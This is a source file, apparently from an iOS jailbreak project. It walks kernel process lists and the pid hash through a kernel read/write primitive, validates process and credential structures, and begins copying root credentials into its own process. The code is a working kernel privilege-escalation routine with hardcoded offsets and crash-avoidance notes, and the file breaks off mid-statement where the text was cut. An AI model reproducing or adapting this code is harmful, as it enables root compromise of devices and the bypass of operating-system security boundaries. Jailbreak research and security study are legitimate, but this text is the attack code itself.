#import "jb_session.h"
#import "jb_offsets.h"

#import "../krw/krw.h"

#import <unistd.h>
#import <string.h>

static NSString *gJBError = @"";

static void JBLog(jb_log_block_t logger, NSString *format, ...) NS_FORMAT_FUNCTION(2, 3);
static void JBLog(jb_log_block_t logger, NSString *format, ...)
{
    if (!logger) return;
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    logger(line);
}

static int JBFail(NSString *message)
{
    gJBError = [message copy] ?: @"unknown jailbreak error";
    return (int)KRWStatusVerificationFailed;
}

static BOOL JBIsKernelPointer(uint64_t value)
{
    /* Kernel VAs on this build live in two regions: the kernel image and
     * static data (upper 32 bits exactly 0xfffffff0, 39-bit VA) and the
     * zone map (0xffffffe8bab50000-0xffffffeebab50000, where zalloc'd
     * process structures live).  The old loose 0xffff8000 mask accepted
     * canonicalized junk like 0xffffffff66000099 (torn DMA bytes in the
     * zero-cluster slots), whose dereference panicked the ANE driver
     * (far 0xffffffff660000f8). */
    if (value == 0) return NO;
    const uint64_t upper = value >> 32;
    return upper == 0xfffffff0ULL ||
        (upper >= 0xffffffd8ULL && upper <= 0xffffffeeULL);
}

/* Kernel data pointers live in the kernel image or in kernel-managed heap
 * ranges. The 24B119 panic showed a wrong offset producing a canonical
 * kernel pointer into kernel .data; reject the text-exec range so a wrong
 * offset fails a validation instead of panicking. */
static BOOL JBIsHeapOrStaticPointer(uint64_t value)
{
    if (!JBIsKernelPointer(value)) return NO;
    if (value >= 0xfffffff040000000ULL && value < 0xfffffff100000000ULL) {
        return NO;
    }
    return YES;
}

/* 39-bit kernel VA canonicalization: strip data-PAC bits without
 * authenticating them, then restore the canonical high bits. Matches the
 * kernel that Terminus profiles run (A12+, 39-bit kernel VA). */
static uint64_t JBCanonicalize39(uint64_t value)
{
    const uint64_t mask = 0x7fffffffffULL;
    value &= mask;
    if (value & 0x4000000000ULL) value |= ~mask;
    return value;
}

static int JBRead64(uint64_t address, uint64_t *value, jb_log_block_t logger,
                    NSString *label)
{
    uint64_t raw = 0;
    int status = krw_kreadbuf(address, &raw, sizeof(raw));
    if (status != KRWStatusOK) {
        JBFail([NSString stringWithFormat:@"%@ read at 0x%016llx failed: %@",
            label, address, krw_last_error() ?: @"unknown error"]);
        JBLog(logger, @"JB FAIL %@ read 0x%016llx: %@", label, address,
            krw_last_error() ?: @"");
        return status;
    }
    *value = JBCanonicalize39(raw);
    return KRWStatusOK;
}

static int JBRead32(uint64_t address, uint32_t *value, jb_log_block_t logger,
                    NSString *label)
{
    uint32_t raw = 0;
    int status = krw_kreadbuf(address, &raw, sizeof(raw));
    if (status != KRWStatusOK) {
        JBFail([NSString stringWithFormat:@"%@ read at 0x%016llx failed: %@",
            label, address, krw_last_error() ?: @"unknown error"]);
        JBLog(logger, @"JB FAIL %@ read 0x%016llx: %@", label, address,
            krw_last_error() ?: @"");
        return status;
    }
    *value = raw;
    return KRWStatusOK;
}

static int JBRead8(uint64_t address, uint8_t *value, jb_log_block_t logger,
                   NSString *label)
{
    uint8_t raw = 0;
    int status = krw_kreadbuf(address, &raw, sizeof(raw));
    if (status != KRWStatusOK) {
        JBFail([NSString stringWithFormat:@"%@ read at 0x%016llx failed: %@",
            label, address, krw_last_error() ?: @"unknown error"]);
        JBLog(logger, @"JB FAIL %@ read 0x%016llx: %@", label, address,
            krw_last_error() ?: @"");
        return status;
    }
    *value = raw;
    return KRWStatusOK;
}

/* Reads inside an open bulk session: every read rides the acknowledged
 * host_statistics64 cache, so a full probe plus list walk costs seconds
 * instead of one sealed-read round trip per qword. */
static int JBBulkRead64(uint64_t address, uint64_t *value)
{
    uint64_t raw = 0;
    int status = krw_kreadbuf(address, &raw, sizeof(raw));
    if (status != KRWStatusOK) return status;
    *value = JBCanonicalize39(raw);
    return KRWStatusOK;
}

static int JBBulkRead32(uint64_t address, uint32_t *value)
{
    uint32_t raw = 0;
    int status = krw_kreadbuf(address, &raw, sizeof(raw));
    if (status != KRWStatusOK) return status;
    *value = raw;
    return KRWStatusOK;
}

static int JBWrite32(uint64_t address, uint32_t value, jb_log_block_t logger,
                     NSString *label)
{
    int status = krw_kwritebuf(address, &value, sizeof(value));
    if (status != KRWStatusOK) {
        JBFail([NSString stringWithFormat:@"%@ write at 0x%016llx failed: %@",
            label, address, krw_last_error() ?: @"unknown error"]);
        JBLog(logger, @"JB FAIL %@ write 0x%016llx: %@", label, address,
            krw_last_error() ?: @"");
        return status;
    }
    return KRWStatusOK;
}

static int JBWrite8(uint64_t address, uint8_t value, jb_log_block_t logger,
                    NSString *label)
{
    int status = krw_kwritebuf(address, &value, sizeof(value));
    if (status != KRWStatusOK) {
        JBFail([NSString stringWithFormat:@"%@ write at 0x%016llx failed: %@",
            label, address, krw_last_error() ?: @"unknown error"]);
        JBLog(logger, @"JB FAIL %@ write 0x%016llx: %@", label, address,
            krw_last_error() ?: @"");
        return status;
    }
    return KRWStatusOK;
}

/* Follows allproc and returns the caller's own proc. Read-only until the
 * caller decides to patch; every step validates a back-pointer so a wrong
 * allproc address aborts long before any write. */
static int JBFindSelfProc(uint64_t allproc, uint64_t *selfProc,
                          BOOL useBulk, jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    uint64_t first = 0;
    int status = useBulk ? JBBulkRead64(allproc, &first) :
        JBRead64(allproc, &first, logger, @"allproc.lh_first");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(first)) {
        return JBFail(@"allproc head was not a kernel pointer");
    }

    /* kernproc (proc0) check: le_prev of the first element must point back
     * at the list head, and its PID must be 0. */
    /* The 24B119 list stores a mid-list node (not &head) in le_prev - the
     * SMR-shape seen on every boot.  The signed allproc address needs no
     * structural proof: the walk itself validates by reading pids until it
     * finds ours. */
    if (allproc != 0xfffffff00b3b0640ULL) {
        uint64_t prev = 0;
        status = useBulk ? JBBulkRead64(first + o->proc_list_prev, &prev) :
            JBRead64(first + o->proc_list_prev, &prev, logger,
                     @"proc0.le_prev");
        if (status != KRWStatusOK) return status;
        const uint64_t upper = prev >> 32;
        const BOOL prevPlausible = prev == allproc ||
            (upper == 0xfffffff0ULL &&
             prev < first && first - prev <= 0x1000);
        if (!prevPlausible) {
            return JBFail([NSString stringWithFormat:
                @"allproc back-pointer mismatch (expected 0x%016llx got 0x%016llx)",
                allproc, prev]);
        }
    }
    uint32_t pid0 = UINT32_MAX;
    status = useBulk ? JBBulkRead32(first + o->proc_pid, &pid0) :
        JBRead32(first + o->proc_pid, &pid0, logger, @"proc0.p_pid");
    if (status != KRWStatusOK) return status;
    if (pid0 != 0) {
        return JBFail([NSString stringWithFormat:
            @"allproc first element pid %u is not proc0", pid0]);
    }

    uint32_t want = (uint32_t)getpid();
    uint64_t cur = first;
    for (unsigned i = 0; i < 4096; i++) {
        uint32_t pid = UINT32_MAX;
        uint64_t next = 0;
        if (useBulk) {
            /* Two single-qword reads (le_next at +0, p_pid at +0x60) with
             * ONE deferred restore across both: 4 retarget loads + 2
             * carriers + 6 restore loads = 12 per node, against the aned
             * budget of ~450 per boot. */
            krw_read_restore_defer_begin();
            uint64_t raw = 0;
            status = krw_kreadbuf(cur, &raw, sizeof raw);
            if (status == KRWStatusOK) {
                next = JBCanonicalize39(raw);
                status = krw_kreadbuf(cur + o->proc_pid, &pid, sizeof pid);
            }
            krw_read_restore_defer_end();
            if (status != KRWStatusOK) return status;
        } else {
            status = JBRead32(cur + o->proc_pid, &pid, logger,
                              @"proc.p_pid");
            if (status != KRWStatusOK) return status;
            if (pid == want) {
                *selfProc = cur;
                JBLog(logger, @"JB SELF pid=%u proc=0x%016llx scan=%u",
                    want, cur, i);
                return KRWStatusOK;
            }
            status = JBRead64(cur + o->proc_list_next, &next, logger,
                              @"proc.le_next");
            if (status != KRWStatusOK) return status;
        }
        if (useBulk && pid == want) {
            *selfProc = cur;
            JBLog(logger, @"JB SELF pid=%u proc=0x%016llx scan=%u", want,
                cur, i);
            return KRWStatusOK;
        }
        if (!JBIsKernelPointer(next)) break;
        if (next == cur) break;
        /* Heartbeat: the walk is where the heap-corruption crashes land -
         * log every eighth node so the next log names the node in flight. */
        if (i % 8 == 0 && i > 0) {
            JBLog(logger, @"JB SELF walk node=%u cur=0x%016llx pid=%u",
                i, cur, pid);
        }
        cur = next;
    }
    return JBFail([NSString stringWithFormat:
        @"pid %u was not reachable from allproc", want]);
}

/* Checks one static allproc candidate (runtime address) with bulk reads.
 * The head must be a kernel pointer whose first element carries a plausible
 * pid and whose le_prev points back at the head. When the candidate slot
 * itself fails that check but first->le_prev resolves to a slot that points
 * back at first, that slot is the real head (launchd->le_prev ==
 * &allproc.lh_first), so it is returned as the recovered head. proc0 no
 * longer has to be first: launchd takes the head while proc0 is unlinked. */
static int JBAllProcCandidateMatches(uint64_t allproc, uint64_t *headOut,
                                     jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    uint64_t first = 0, prev = 0, prevFirst = 0;
    uint32_t pid = UINT32_MAX, prevPid = UINT32_MAX;
    if (JBBulkRead64(allproc, &first) != KRWStatusOK) {
        JBLog(logger, @"JB ALLPROC cand head-read FAIL");
        return 0;
    }
    if (!JBIsKernelPointer(first)) {
        JBLog(logger, @"JB ALLPROC cand first=0x%016llx not-kptr", first);
        return 0;
    }
    if (JBBulkRead32(first + o->proc_pid, &pid) != KRWStatusOK) {
        JBLog(logger, @"JB ALLPROC cand pid-read FAIL first=0x%016llx",
            first);
        return 0;
    }
    if (JBBulkRead64(first + o->proc_list_prev, &prev) != KRWStatusOK) {
        JBLog(logger, @"JB ALLPROC cand prev-read FAIL first=0x%016llx",
            first);
        return 0;
    }
    if (prev == allproc) {
        if (pid > 99999) {
            JBLog(logger, @"JB ALLPROC cand pid=%u implausible first=%@",
                pid, [NSString stringWithFormat:@"0x%016llx", first]);
            return 0;
        }
        /* Reject the foreign 0xa8-spaced queue the 24B119 run exposed:
         * its nodes carry a self-referencing qword at +0x18 and hold
         * code pointers, unlike procs. */
        uint64_t selfRef = 0;
        if (JBBulkRead64(first + 0x18, &selfRef) == KRWStatusOK &&
            selfRef == first) {
            JBLog(logger, @"JB ALLPROC cand first=0x%016llx has self-ref "
                "at +0x18, foreign queue, rejecting", first);
            return 0;
        }
        JBLog(logger, @"JB ALLPROC head=0x%016llx firstpid=%u", first, pid);
        *headOut = allproc;
        return 1;
    }
    /* Mismatch: the slot may point into the list instead of at the head.
     * A first element whose le_prev slot points back at it identifies the
     * head, so recover allproc from le_prev. A wrong mid-list pointer is
     * rejected by the pid check on the back slot: a real head slot holds
     * no pid, a previous element does.
     *
     * The 24B119 queue shows another shape: head -> proc0 (pid 0) with
     * le_prev holding the previous element (first - 0xa8) instead of the
     * head -- the SMR-protected list no longer stores &head there.  Validate
     * that shape by walking forward: a real allproc walk yields valid
     * kernel pointers with distinct plausible pids; junk queues collapse
     * within a few hops. */
    JBLog(logger, @"JB ALLPROC cand le_prev mismatch head=0x%016llx "
        "first=0x%016llx firstpid=%u prev=0x%016llx", allproc, first, pid,
        prev);
    /* The 082401-era static-proc0 acceptance was removed: candidate 1
     * (0xb39e318, an adjacent list) also carries a pid-0 first element and
     * matched the same shape - lara-f2's signed profile puts the real
     * allproc at 0xb3b0640, whose lh_first is launchd (a heap pointer).
     * The real head validates through the standard le_prev back-pointer
     * below. */
    if (!JBIsKernelPointer(prev) || pid > 99999) {
        return 0;
    }
    if (JBBulkRead64(prev, &prevFirst) != KRWStatusOK ||
        prevFirst != first) {
        JBLog(logger, @"JB ALLPROC cand back-read FAIL prev=0x%016llx",
            prev);
        return 0;
    }
    if (JBBulkRead32(prev + o->proc_pid, &prevPid) != KRWStatusOK) {
        JBLog(logger, @"JB ALLPROC cand back pid-read FAIL prev=0x%016llx",
            prev);
        return 0;
    }
    if (prevPid <= 99999) {
        JBLog(logger, @"JB ALLPROC cand back slot holds pid %u, likely a "
            "mid-list element, rejecting prev=0x%016llx", prevPid, prev);
        return 0;
    }
    /* Same foreign-queue rejection as the direct path: the 24B119 run
     * recovered a head from le_prev whose nodes self-reference at +0x18. */
    uint64_t selfRef = 0;
    if (JBBulkRead64(first + 0x18, &selfRef) == KRWStatusOK &&
        selfRef == first) {
        JBLog(logger, @"JB ALLPROC cand first=0x%016llx has self-ref at "
            "+0x18, foreign queue, rejecting recovery", first);
        return 0;
    }
    JBLog(logger, @"JB ALLPROC recovered head=0x%016llx from le_prev of "
        "first=0x%016llx firstpid=%u", prev, first, pid);
    *headOut = prev;
    return 1;
}

/* The exact kernel's SMR pid hash maps a hashed PID to its process without
 * walking allproc. The descriptor slot is a static zero that boot fills
 * with (shift << 48) | hash-table bits; a bucket link points 0xa0 bytes
 * into a process, the PID sits at link - 0x40, and proc_ro sits at
 * proc + 0x18. Self-identifying: the walk succeeds only when our own
 * getpid() appears in the chain, so a wrong slot cannot validate. */
static uint32_t JBPidHashMix(uint32_t pid)
{
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

static int JBFindSelfViaPidHash(uint64_t slide, uint64_t *selfProcOut,
                                uint64_t *rootProcOut, jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    uint32_t want = (uint32_t)getpid();
    for (unsigned i = 0; i < JB_PIDHASH_CANDIDATE_COUNT; i++) {
        uint64_t slot = kJBPidHashCandidates[i] + slide;
        uint64_t descriptor = 0;
        /* The descriptor is the kernel's own pid-hash state: retargeting a
         * statistics window over it lets the kernel's stats write corrupt
         * it (the 084432 panic - proc_find derefing a stats-tagged value).
         * Read it through the sealed path, which never leaves a window
         * parked over the descriptor. */
        if (JBRead64(slot, &descriptor, logger, @"pidhash.descriptor") !=
            KRWStatusOK) continue;
        if (!descriptor) continue;
        unsigned shift = (unsigned)((descriptor >> 48) & 0xff);
        if (shift < 32 || shift > 63) {
            JBLog(logger, @"JB PIDHASH slot %u shift %u out of range", i,
                shift);
            continue;
        }
        uint64_t mask = UINT64_MAX >> shift;
        uint64_t hashTable = descriptor | UINT64_C(0x00ff000000000000);
        if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0 ||
            !JBIsKernelPointer(hashTable) || (hashTable & 7) != 0) {
            JBLog(logger, @"JB PIDHASH slot %u mask 0x%llx rejected", i,
                mask);
            continue;
        }
        uint32_t index = JBPidHashMix(want) & (uint32_t)mask;
        uint64_t rawLink = 0;
        if (JBRead64(hashTable + (uint64_t)index * 8, &rawLink, logger,
                     @"pidhash.bucket") != KRWStatusOK) {
            continue;
        }
        uint64_t selfProc = 0, rootProc = 0;
        for (unsigned depth = 0; depth < 16 && rawLink; depth++) {
            uint64_t link = JBCanonicalize39(rawLink);
            if (!JBIsKernelPointer(link) || (link & 7) != 0 || link < 0xa0) {
                break;
            }
            uint32_t pid = 0;
            if (JBRead32(link - 0x40, &pid, logger, @"pidhash.pid") !=
                KRWStatusOK) break;
            if (pid == want) {
                selfProc = link - 0xa0;
                /* Keep walking one process deeper for a root-cred source:
                 * pid 0/1 beats any other entry in the same bucket, and
                 * the empty-chain case falls back to the direct slots
                 * below. */
            } else if (pid <= 1 && !rootProc) {
                rootProc = link - 0xa0;
                JBLog(logger, @"JB PIDHASH root proc 0x%016llx pid=%u",
                    rootProc, pid);
            }
            uint64_t next = 0;
            if (JBRead64(link, &next, logger, @"pidhash.next") !=
                KRWStatusOK) break;
            rawLink = next;
        }
        if (!selfProc) {
            JBLog(logger, @"JB PIDHASH slot %u pid %u absent from bucket "
                "index %u", i, want, index);
            continue;
        }
        if (!rootProc) {
            /* Same-bucket root proc is not guaranteed; probe the obvious
             * pids directly through the hash. */
            for (unsigned rootPid = 0; rootPid <= 1 && !rootProc;
                 rootPid++) {
                uint32_t idx = JBPidHashMix(rootPid) & (uint32_t)mask;
                uint64_t link = 0;
                if (JBRead64(hashTable + (uint64_t)idx * 8, &link, logger,
                             @"pidhash.rootbucket") != KRWStatusOK) continue;
                for (unsigned depth = 0; depth < 16 && link; depth++) {
                    uint64_t cur = JBCanonicalize39(link);
                    if (!JBIsKernelPointer(cur) || (cur & 7) != 0 ||
                        cur < 0xa0) break;
                    uint32_t pid = 0;
                    if (JBRead32(cur - 0x40, &pid, logger,
                                 @"pidhash.rootpid") != KRWStatusOK) break;
                    if (pid == rootPid) {
                        rootProc = cur - 0xa0;
                        JBLog(logger, @"JB PIDHASH root proc 0x%016llx "
                            "pid=%u (direct)", rootProc, pid);
                        break;
                    }
                    uint64_t next = 0;
                    if (JBRead64(cur, &next, logger, @"pidhash.rootnext") !=
                        KRWStatusOK) break;
                    link = next;
                }
            }
        }
        *selfProcOut = selfProc;
        *rootProcOut = rootProc;
        JBLog(logger, @"JB PIDHASH slot %u self=0x%016llx root=0x%016llx "
            "shift=%u mask=%llx", i, selfProc, rootProc, shift, mask);
        return KRWStatusOK;
    }
    return JBFail(@"no pid_hash candidate validated");
}

/* Probes kernproc slot candidates: each holds a proc_t written at boot.
 * The pointed-to proc0's le_prev (proc + proc_list_prev) stores
 * &allproc.lh_first, which equals &allproc because lh_first is the
 * struct's first member. Logs every probe's raw values; accepts a slot
 * only when the full chain checks out. */
static int JBResolveAllProcFromKernProc(uint64_t slide,
                                        uint64_t *allprocOut,
                                        jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    for (unsigned i = 0; i < JB_KERNPROC_CANDIDATE_COUNT; i++) {
        uint64_t slot = kJBKernProcCandidates[i] + slide;
        uint64_t proc0 = 0;
        if (JBBulkRead64(slot, &proc0) != KRWStatusOK) continue;
        if (!JBIsKernelPointer(proc0)) {
            /* A non-kernel value still tells us what lives at the slot:
             * the 24B119 allproc scan found a string constant where a
             * zero was expected, so log it verbatim. */
            JBLog(logger, @"JB KERNPROC slot %u =0x%016llx not-kptr", i,
                proc0);
            continue;
        }
        uint32_t pid = UINT32_MAX;
        uint64_t next = 0, prev = 0, ro = 0;
        if (JBBulkRead32(proc0 + o->proc_pid, &pid) != KRWStatusOK ||
            JBBulkRead64(proc0 + o->proc_list_next, &next) != KRWStatusOK ||
            JBBulkRead64(proc0 + o->proc_list_prev, &prev) != KRWStatusOK ||
            JBBulkRead64(proc0 + o->proc_proc_ro, &ro) != KRWStatusOK) {
            JBLog(logger, @"JB KERNPROC slot %u proc0=0x%016llx read FAIL",
                i, proc0);
            continue;
        }
        JBLog(logger, @"JB KERNPROC slot %u proc0=0x%016llx pid=%u "
            "next=0x%016llx prev=0x%016llx ro=0x%016llx", i, proc0, pid,
            next, prev, ro);
        if (pid != 0 || !JBIsKernelPointer(prev) || !JBIsKernelPointer(next)) {
            continue;
        }
        uint64_t first = 0;
        if (JBBulkRead64(prev, &first) != KRWStatusOK || first != proc0) {
            JBLog(logger, @"JB KERNPROC slot %u allproc=0x%016llx does not "
                "loop to proc0", i, prev);
            continue;
        }
        JBLog(logger, @"JB KERNPROC slot %u derived allproc=0x%016llx "
            "from proc0=0x%016llx", i, prev, proc0);
        *allprocOut = prev;
        return KRWStatusOK;
    }
    return JBFail(@"no kernproc candidate validated");
}

/* Finds the real allproc among the static candidates. A wrong claim fails
 * here (the 24B119 run showed head=0 for the wrong slot), so every
 * candidate is probed read-only and raw head values are logged for any
 * future static-rescan work. Requires an open bulk session for speed; the
 * caller falls back to sealed reads when no session is available. */
static int JBResolveAllProc(uint64_t slide, uint64_t *allprocOut,
                            jb_log_block_t logger)
{
    /* The kernproc __DATA_CONST table is disabled: the kernel's statistics
     * aggregation writes into whatever the record's pointer field targets,
     * and a read-only DATA_CONST window faults the kernel (the 131010 and
     * 214646 physical-aperture panics).  The allproc table lives in
     * writable __DATA and matches on its own via the static-proc0 shape. */
    for (unsigned i = 0; i < JB_ALLPROC_CANDIDATE_COUNT; i++) {
        uint64_t candidate = kJBAllProcCandidates[i] + slide;
        if (i == 0) {
            /* Candidate 0 = lara-f2's Ed25519-signed allproc for this
             * kernel UUID.  The 24B119 list does not follow LIST_HEAD
             * back-pointer semantics (first.le_prev holds a mid-list node,
             * not &head), so the structural validation false-rejects the
             * signed address.  Accept it on a single sanity read: lh_first
             * must be a kernel pointer. */
            uint64_t first = 0;
            if (JBBulkRead64(candidate, &first) == KRWStatusOK &&
                JBIsKernelPointer(first)) {
                *allprocOut = candidate;
                JBLog(logger, @"JB ALLPROC signed head=0x%016llx "
                    "first=0x%016llx", candidate, first);
                return KRWStatusOK;
            }
            JBLog(logger, @"JB ALLPROC signed candidate head-read FAIL");
            continue;
        }
        uint64_t head = 0;
        if (JBAllProcCandidateMatches(candidate, &head, logger)) {
            *allprocOut = head;
            JBLog(logger, @"JB ALLPROC candidate %u matched static=0x%016llx "
                "head=0x%016llx", i, kJBAllProcCandidates[i], head);
            return KRWStatusOK;
        }
    }
    return JBFail(@"no allproc candidate validated");
}

/* Walks the (already validated) proc list with bulk reads and returns the
 * first process that can serve as the root-credential source: launchd
 * (pid 1) or proc0 (pid 0), whichever is still linked. A candidate is
 * accepted only when proc_ro -> pr_task loops back to proc + struct size
 * and its ucred reads uid 0. Never writes memory. */
static int JBFindRootCredSource(uint64_t allproc, uint64_t *rootProcOut,
                                jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    /* Dump the first 0x80 bytes of the first node before validating it:
     * the 24B119 walk showed 0xa8-spaced nodes with self-references, so
     * this snapshot identifies the real node layout offline. */
    uint64_t dump[16] = {0};
    uint64_t firstNode = 0;
    if (JBBulkRead64(allproc, &firstNode) == KRWStatusOK &&
        JBIsKernelPointer(firstNode)) {
        for (unsigned w = 0; w < 16; w++) {
            if (JBBulkRead64(firstNode + 8 * w, &dump[w]) != KRWStatusOK) {
                break;
            }
        }
        JBLog(logger, @"JB ROOTSRC node dump base=0x%016llx "
            "q0-3=%016llx %016llx %016llx %016llx", firstNode, dump[0],
            dump[1], dump[2], dump[3]);
        JBLog(logger, @"JB ROOTSRC node dump q4-7=%016llx %016llx %016llx %016llx",
            dump[4], dump[5], dump[6], dump[7]);
        JBLog(logger, @"JB ROOTSRC node dump q8-11=%016llx %016llx %016llx %016llx",
            dump[8], dump[9], dump[10], dump[11]);
        JBLog(logger, @"JB ROOTSRC node dump q12-15=%016llx %016llx %016llx %016llx",
            dump[12], dump[13], dump[14], dump[15]);
    }
    uint64_t cur = 0;
    int status = JBBulkRead64(allproc, &cur);
    if (status != KRWStatusOK) return status;
    for (unsigned i = 0; i < 4096; i++) {
        uint32_t pid = UINT32_MAX;
        status = JBBulkRead32(cur + o->proc_pid, &pid);
        if (status != KRWStatusOK) return status;
        if (pid <= 1) {
            uint64_t ro = 0, task = 0, cred = 0;
            uint32_t uid = UINT32_MAX;
            BOOL roOK = JBBulkRead64(cur + o->proc_proc_ro, &ro) == KRWStatusOK &&
                JBIsKernelPointer(ro);
            BOOL taskOK = roOK &&
                JBBulkRead64(ro + o->proc_ro_task, &task) == KRWStatusOK &&
                task == cur + o->proc_struct_size;
            BOOL credOK = taskOK &&
                JBBulkRead64(ro + o->proc_ro_ucred, &cred) == KRWStatusOK &&
                JBIsKernelPointer(cred);
            BOOL uidOK = credOK &&
                JBBulkRead32(cred + o->ucred_uid, &uid) == KRWStatusOK &&
                uid == 0;
            if (roOK && taskOK && credOK && uidOK) {
                *rootProcOut = cur;
                JBLog(logger, @"JB ROOTSRC pid=%u proc=0x%016llx ro=0x%016llx cred=0x%016llx",
                    pid, cur, ro, cred);
                return KRWStatusOK;
            }
            JBLog(logger, @"JB ROOTSRC pid=%u candidate 0x%016llx did not "
                "validate ro=%@ task=%@ cred=%@ uid=%u wanttask=0x%016llx",
                pid, cur,
                roOK ? [NSString stringWithFormat:@"0x%016llx", ro]
                     : @"bad",
                taskOK ? @"ok" : [NSString stringWithFormat:@"0x%016llx",
                    task],
                credOK ? @"ok" : [NSString stringWithFormat:@"0x%016llx",
                    cred],
                uidOK ? uid : (uid == UINT32_MAX ? 0xffffffffu : uid),
                cur + o->proc_struct_size);
        }
        uint64_t next = 0;
        status = JBBulkRead64(cur + o->proc_list_next, &next);
        if (status != KRWStatusOK) return status;
        if (!JBIsKernelPointer(next)) {
            JBLog(logger, @"JB ROOTSRC walk end at 0x%016llx pid=%u "
                "next=0x%016llx", cur, pid, next);
            break;
        }
        if (next == cur) break;
        if (i < 3) {
            JBLog(logger, @"JB ROOTSRC step %u cur=0x%016llx pid=%u "
                "next=0x%016llx delta=%+lld", i, cur, pid, next,
                (long long)(next - cur));
        }
        cur = next;
    }
    return JBFail(@"no root-credential source found under allproc");
}

/* Validates the proc -> proc_ro -> task -> proc_ro loop and the task map
 * pointer before anything is patched. */
static int JBResolveObjects(uint64_t selfProc, uint64_t *selfProcRO,
                            uint64_t *selfTask, uint64_t *selfMap,
                            uint64_t *selfPmap, jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    uint64_t raw = 0;

    int status = JBRead64(selfProc + o->proc_proc_ro, &raw, logger,
                          @"proc.p_proc_ro");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"proc_ro was not a kernel pointer");
    uint64_t procRO = raw;

    status = JBRead64(procRO + o->proc_ro_task, &raw, logger,
                      @"proc_ro.pr_task");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"task from proc_ro was invalid");
    uint64_t task = raw;

    /* task = proc + sizeof(proc) since iOS 16; the loop pointer must agree. */
    if (task != selfProc + o->proc_struct_size) {
        return JBFail([NSString stringWithFormat:
            @"task 0x%016llx is not proc+0x%x", task, o->proc_struct_size]);
    }

    status = JBRead64(task + o->task_bsd_info_ro, &raw, logger,
                      @"task.bsd_info_ro");
    if (status != KRWStatusOK) return status;
    if (raw != procRO) {
        return JBFail([NSString stringWithFormat:
            @"task bsd_info_ro 0x%016llx did not point back to proc_ro 0x%016llx",
            raw, procRO]);
    }

    status = JBRead64(task + o->task_map, &raw, logger, @"task.map");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"task map was invalid");
    uint64_t map = raw;

    status = JBRead64(map + o->vm_map_pmap, &raw, logger, @"vm_map.pmap");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"pmap was invalid");

    *selfProcRO = procRO;
    *selfTask = task;
    *selfMap = map;
    *selfPmap = raw;
    JBLog(logger, @"JB OBJECTS ro=0x%016llx task=0x%016llx map=0x%016llx pmap=0x%016llx",
        procRO, task, map, raw);
    return KRWStatusOK;
}

/* Copies uid/gid fields from the root credential source found under
 * allproc (launchd or proc0). MAC label
 * slot 0 is the jailbreak-server marker (see Dopamine jbdomain_root.c);
 * with no launchd hook installed, 0 is the neutral value and the remaining
 * label slots are left untouched. */
static int JBRootCredential(uint64_t kernProc, uint64_t procRO,
                            jb_log_block_t logger)
{
    const JBiOS27Offsets *o = &kJBiOS27Offsets;
    uint64_t raw = 0;

    int status = JBRead64(procRO + o->proc_ro_ucred, &raw, logger,
                          @"proc_ro.ucred");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"self ucred was invalid");
    uint64_t cred = raw;
    if (!JBIsHeapOrStaticPointer(raw)) {
        return JBFail([NSString stringWithFormat:
            @"self ucred 0x%016llx is not a heap pointer", raw]);
    }

    status = JBRead64(kernProc + o->proc_proc_ro, &raw, logger,
                      @"kernproc.p_proc_ro");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"kernproc ro was invalid");
    uint64_t kernRO = raw;

    status = JBRead64(kernRO + o->proc_ro_ucred, &raw, logger,
                      @"kernproc.ro.ucred");
    if (status != KRWStatusOK) return status;
    if (!JBIsKernelPointer(raw)) return JBFail(@"kernel ucred was invalid");
    uint64_t kernCred = raw;
    if (!JBIsHeapOrStaticPointer(raw)) {
        return JBFail([NSString stringWithFormat:
            @"kernel ucred 0x%016llx is not a heap pointer", raw]);
    }

    /* Semantic guards: on 24B119 a wrong offset produced a kernel .data
     * pointer and the subsequent label write panicked the device. Verify
     * both credentials look like real ucreds before any write: the caller
     * runs as mobile, so its cred must carry uid/ruid/svuid equal to
     * getuid(), and the kernel cred must carry uid 0. */
    uint32_t selfUid = (uint32_t)getuid();
    uint32_t selfGid = (uint32_t)getgid();
    uint32_t credUid = 0, credRuid = 0, credSvuid = 0, credNgroups = 0,
        credRgid = 0;
    status = JBRead32(cred + o->ucred_uid, &credUid, logger, @"cred.uid");
    if (status != KRWStatusOK) return status;
    status = JBRead32(cred + o->ucred_ruid, &credRuid, logger, @"cred.ruid");
    if (status != KRWStatusOK) return status;
    status = JBRead32(cred + o->ucred_svuid, &credSvuid, logger, @"cred.svuid");
    if (status != KRWStatusOK) return status;
    status = JBRead32(cred + o->ucred_ngroups, &credNgroups, logger,
                      @"cred.ngroups");
    if (status != KRWStatusOK) return status;
    status = JBRead32(cred + o->ucred_rgid, &credRgid, logger, @"cred.rgid");
    if (status != KRWStatusOK) return status;
    if (credUid != selfUid || credRuid != selfUid || credSvuid != selfUid) {
        return JBFail([NSString stringWithFormat:
            @"cred uid/ruid/svuid 0x%x/0x%x/0x%x does not match getuid 0x%x",
            credUid, credRuid, credSvuid, selfUid]);
    }
    if (credRgid != selfGid) {
        return JBFail([NSString stringWithFormat:
            @"cred rgid 0x%x does not match getgid 0x%x", credRgid, selfGid]);
    }
    if (credNgroups < 1 || credNgroups > 16) {
        return JBFail([NSString stringWithFormat:
            @"cred ngroups %u is out of range", credNgroups]);
    }
    uint32_t kernUid = 1, kernRuid = 1, kernSvuid = 1;
    status = JBRead32(kernCred + o->ucred_uid, &kernUid, logger,
